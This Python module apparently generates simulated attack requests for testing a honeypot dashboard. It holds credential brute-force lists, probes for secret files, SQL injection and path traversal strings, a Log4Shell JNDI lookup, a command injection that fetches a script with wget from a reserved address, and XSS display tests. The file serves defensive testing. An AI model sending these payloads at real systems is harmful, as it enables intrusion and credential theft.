"""Request samples and simulated addresses shared by the two development tools.

Every address here is reserved for documentation, benchmarking or loopback use, so no real network is
ever shown as an attacker. The dashboard maps them back to countries in dashboard/server/geo.ts.
"""

from __future__ import annotations

import json
import random
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
COUNTRIES: list[str] = json.loads((ROOT / "dashboard/server/mock-countries.json").read_text("utf-8"))

BROWSER = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0 Safari/537.36"
USERS = ("admin", "administrator", "root", "test", "editor", "webmaster", "user", "wordpress")
PASSWORDS = ("123456", "password", "admin", "admin123", "qwerty", "letmein", "P@ssw0rd", "111111", "changeme")
# Joined at run time so that antivirus tools do not mistake this source file for an exploit.
JNDI = "$" + "{jndi:ldap://192.0.2.10/a}"


def raw_request(method: str, target: str, agent: str = BROWSER, body: str = "", **headers: str) -> bytes:
    lines = [f"{method} {target} HTTP/1.1", "Host: honeypot.example", f"User-Agent: {agent}"]
    lines += [f"{name.replace('_', '-')}: {value}" for name, value in headers.items()]
    if body:
        lines += ["Content-Type: application/x-www-form-urlencoded", f"Content-Length: {len(body.encode())}"]
    return "\r\n".join([*lines, "", body]).encode("utf-8")


def blog_login(rng: random.Random) -> bytes:
    body = f"log={rng.choice(USERS)}&pwd={rng.choice(PASSWORDS)}&wp-submit=Log+In"
    return raw_request("POST", "/wp-login.php", body=body)


def panel_login(rng: random.Random) -> bytes:
    path, user, secret = rng.choice(
        (("/admin", "username", "password"), ("/phpmyadmin/index.php", "pma_username", "pma_password"))
    )
    return raw_request("POST", path, body=f"{user}={rng.choice(USERS)}&{secret}={rng.choice(PASSWORDS)}")


def file_scan(rng: random.Random) -> bytes:
    path = rng.choice(
        ("/.env", "/.env", "/.env.production", "/.git/config", "/wp-config.php.bak", "/backup.sql", "/config.json",
         "/.aws/credentials", "/phpinfo.php")
    )  # fmt: skip
    return raw_request("GET", path, agent=rng.choice((BROWSER, "python-requests/2.32", "Go-http-client/1.1")))


def panel_scan(rng: random.Random) -> bytes:
    path = rng.choice(
        ("/wp-login.php", "/phpmyadmin/", "/admin", "/administrator", "/xmlrpc.php", "/manager/html", "/solr/",
         "/actuator/health", "/user/login")
    )  # fmt: skip
    return raw_request("GET", path, agent=rng.choice((BROWSER, "Mozilla/5.0 zgrab/0.x")))


def sqli(rng: random.Random) -> bytes:
    return raw_request(
        "GET",
        rng.choice(
            ("/item.php?id=1%27%20OR%20%271%27=%271", "/item.php?id=1+UNION+ALL+SELECT+NULL,NULL,NULL",
             "/news?id=1%20AND%20SLEEP(5)", "/list?sort=1%27--%20-")
        ),
        agent=rng.choice((BROWSER, "sqlmap/1.9")),
    )  # fmt: skip


def traversal(rng: random.Random) -> bytes:
    return raw_request(
        "GET",
        rng.choice(
            ("/../../../../etc/passwd", "/static/..%2f..%2f..%2fetc%2fpasswd", "/view?file=../../../../etc/shadow",
             "/cgi-bin/.%2e/.%2e/.%2e/etc/passwd")
        ),
    )  # fmt: skip


def injection(rng: random.Random) -> bytes:
    choice = rng.randrange(4)
    if choice == 0:
        return raw_request("GET", "/", agent=JNDI)
    if choice == 1:
        return raw_request("GET", "/ping?host=127.0.0.1;wget%20http://192.0.2.10/x.sh", agent="Hello, World")
    if choice == 2:
        return raw_request("GET", "/search?q={{7*7}}")
    return raw_request("GET", "/shell?cd+/tmp;uname;id")


def home(rng: random.Random) -> bytes:
    return raw_request("GET", rng.choice(("/", "/", "/favicon.ico", "/robots.txt")))


def not_http(rng: random.Random) -> bytes:
    return b"\x16\x03\x01\x00\xee\x01\x00\x00\xea\x03\x03" + rng.randbytes(24)


# Text that tries to run as code or load an outside picture when a careless viewer shows it.
DISPLAY_TESTS = (
    raw_request("GET", "/<script>document.title='PWNED'</script>"),
    raw_request("GET", "/<img src=http://192.0.2.10/leak.png onerror=document.title='PWNED'>"),
    raw_request("GET", "/", agent="<svg onload=document.title='PWNED'>\u202egnp.exe"),
    raw_request("POST", "/wp-login.php", body="log=<b onmouseover=alert(1)>admin</b>&pwd=<script>alert(1)</script>"),
)

# behaviour, share of visits, requests per visit
PROFILES = (
    (blog_login, 14, (8, 45)),
    (panel_login, 8, (5, 25)),
    (file_scan, 30, (3, 24)),
    (panel_scan, 26, (3, 18)),
    (sqli, 7, (3, 24)),
    (traversal, 7, (2, 12)),
    (injection, 7, (1, 8)),
    (home, 24, (1, 3)),
    (not_http, 8, (1, 3)),
)
